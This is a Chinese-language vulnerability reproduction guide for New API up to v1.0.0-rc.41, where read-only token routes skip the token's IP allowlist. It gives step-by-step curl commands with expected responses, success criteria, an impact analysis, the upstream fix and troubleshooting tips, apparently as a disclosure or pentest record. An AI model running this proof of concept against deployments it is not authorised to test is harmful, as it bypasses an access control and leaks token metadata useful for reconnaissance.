## 前置条件

- 目标为 New API <= v1.0.0-rc.41（含以其为基的定制构建）。判版本：响应头 `X-New-Api-Version`，或看 `/api/status`。
- 存在 `/api/usage/token/`、`/api/log/token` 两条 TokenAuthReadOnly 路由（**尾斜杠必需**，无斜杠返回 301）。
- 一个可登录的普通账号（能自建 API 令牌）。
- 自建令牌的 `allow_ips` 设为**不含测试机出口 IP** 的网段（如 `192.0.2.0/24`）。

## 复现步骤

### 1. 登录拿 JWT（15 分钟有效，过期重登）

```bash
curl -sS --noproxy '*' -X POST 'https://<host>/api/user/login' \
  -H 'Content-Type: application/json' \
  -d '{"username":"<REDACTED>","password":"<REDACTED>"}'
# 200 {"data":{"access_token":"eyJ...","access_expires_at":1794258464}}
```

### 2. 建一个白名单不含测试机 IP 的令牌

```bash
curl -sS --noproxy '*' -X POST 'https://<host>/api/token/' \
  -H "Authorization: Bearer <JWT>" -H 'Content-Type: application/json' \
  -d '{"name":"ipguard","remain_quota":500000,"expired_time":-1,"unlimited_quota":false,"allow_ips":"192.0.2.0/24"}'
# 200 {"message":"","success":true}；记下令牌 id（下称 <tid>）
# 回读 GET /api/token/ 确认 allow_ips=192.0.2.0/24、status=1
```

### 3. 取完整 key（列表接口只返回掩码）

```bash
curl -sS --noproxy '*' -X POST "https://<host>/api/token/<tid>/key" \
  -H "Authorization: Bearer <JWT>"
# 200 {"data":{"key":"sk-..."}}
```

### 4. 关键一步：白名单外 IP 读令牌元数据 → 200（漏洞成立）

```bash
curl -i -sS --noproxy '*' 'https://<host>/api/usage/token/' \
  -H "Authorization: Bearer sk-<KEY>"
```

```http
HTTP/2 200
{"code":true,"data":{"expires_at":0,"model_limits":{},"model_limits_enabled":false,
 "name":"ipguard","object":"token_usage","total_available":500000,
 "total_granted":500000,"total_used":0,"unlimited_quota":false},"message":"ok"}
```

### 5. 同一令牌、同一出口 IP 打 TokenAuth 路由 → 403（证明确在白名单外）

```bash
curl -i -sS --noproxy '*' 'https://<host>/v1/models' \
  -H "Authorization: Bearer sk-<KEY>"
# HTTP/2 403
# {"error":{"code":"access_denied","message":"您的 IP 不在令牌允许访问的列表中 (...)",
#   "type":"new_api_error"}}
```

### 6. 第二个只读路由同样放行

```bash
curl -i -sS --noproxy '*' 'https://<host>/api/log/token' \
  -H "Authorization: Bearer sk-<KEY>"
# HTTP/2 200 {"data":[],"message":"","success":true}
# 附 ?token_id=<他人id>&user_id=1 无效：handler 用中间件解析出的本令牌 token_id，不读 query
```

### 7. 收尾对照：清空 allow_ips 后同一令牌恢复 200

```bash
curl -sS --noproxy '*' -X PUT 'https://<host>/api/token/' \
  -H "Authorization: Bearer <JWT>" -H 'Content-Type: application/json' \
  -d '{"id":<tid>,"name":"ipguard","expired_time":-1,"remain_quota":500000,
       "unlimited_quota":false,"model_limits_enabled":false,"model_limits":"","allow_ips":""}'
# 200；随后 GET /v1/models -> 200 len≈7735 {"data":[{"id":"..."}]}
# 证明 403 由 IP 白名单触发，而非令牌本身无效/被禁用
```

双主机/路径变体：同一后端在多个域名下响应；`/api/usage/token`（无尾斜杠）→ 301 → `.../token/`，`/api/log/token/`→ 301→`.../token`。未见额外同类变体路由。

## 判据

- 步骤 4 返回 200 且带出本令牌 `name/total_granted/total_available`，**同时**步骤 5 返回 403 → 绕过成立。
- 若步骤 5 也是 200，说明 allow_ips 未真正保存或测试机在该网段内，不算命中。

## 影响边界（为什么到此为止）

- `TokenAuthReadOnly` 全源码仅 2 个挂载点：`router/api-router.go` 的 `/api/usage/token/`、`/api/log/token`，均为只读 GET。
- `GetTokenUsage` 只返回**本令牌**字段，无 IDOR；`GetLogByKey` 用 `c.GetInt("token_id")`（中间件由 Authorization 查出的令牌），不读 query，无法指向他人令牌。
- `GetTokenByKey` 为 `WHERE key = ?` 精确匹配；`common.keyChars` 仅 `[0-9a-zA-Z]`（不含 `-`），故 `strings.Split(key,"-")[0]` 截断成他人 key 的路径不成立。
- sk- 令牌打 UserAuth 路由（/api/user/self、/api/log/self 等）返回 401 `ACCESS_TOKEN_LEGACY_RETIRED`；打 `/v1/chat/completions` 仍被 TokenAuth 的 IP 白名单 403。无向 JWT 面横向、无写入、无推理/计费滥用。
- 实际价值：令牌泄露后的止损控制（IP 白名单）在只读面失效，可读出令牌归属 username、调用方 ip、request_id、模型名，用于侦察与关联。

## 修复

回补上游 commit `7de10f2c60`（v1.0.0-rc.45 起）：在 `TokenAuthReadOnly` 中取真实客户端 IP，执行 `token.GetIpLimits()` + `common.IsIpInCIDRList()`，不通过返回 403 `MsgAuthTokenIPNotAllowed`；并统一 TokenAuth 与 TokenAuthReadOnly 的 key 解析。

## 失败时的常见原因

- 路由少了尾斜杠 → 301，未跟随即拿不到 handler 结果。
- JWT 过期（仅 15 分钟）→ 401，重新登录。
- 用 `/api/token/` 列表里的掩码 key 去调用 → 401/无效，必须走 `/api/token/{id}/key` 取完整 key。
- `allow_ips` 没保存成功（PUT 后回读 `GET /api/token/` 确认）。
- 目标已是 rc.45+ → `/api/usage/token/` 也返回 403，控制已修复，不是漏洞。
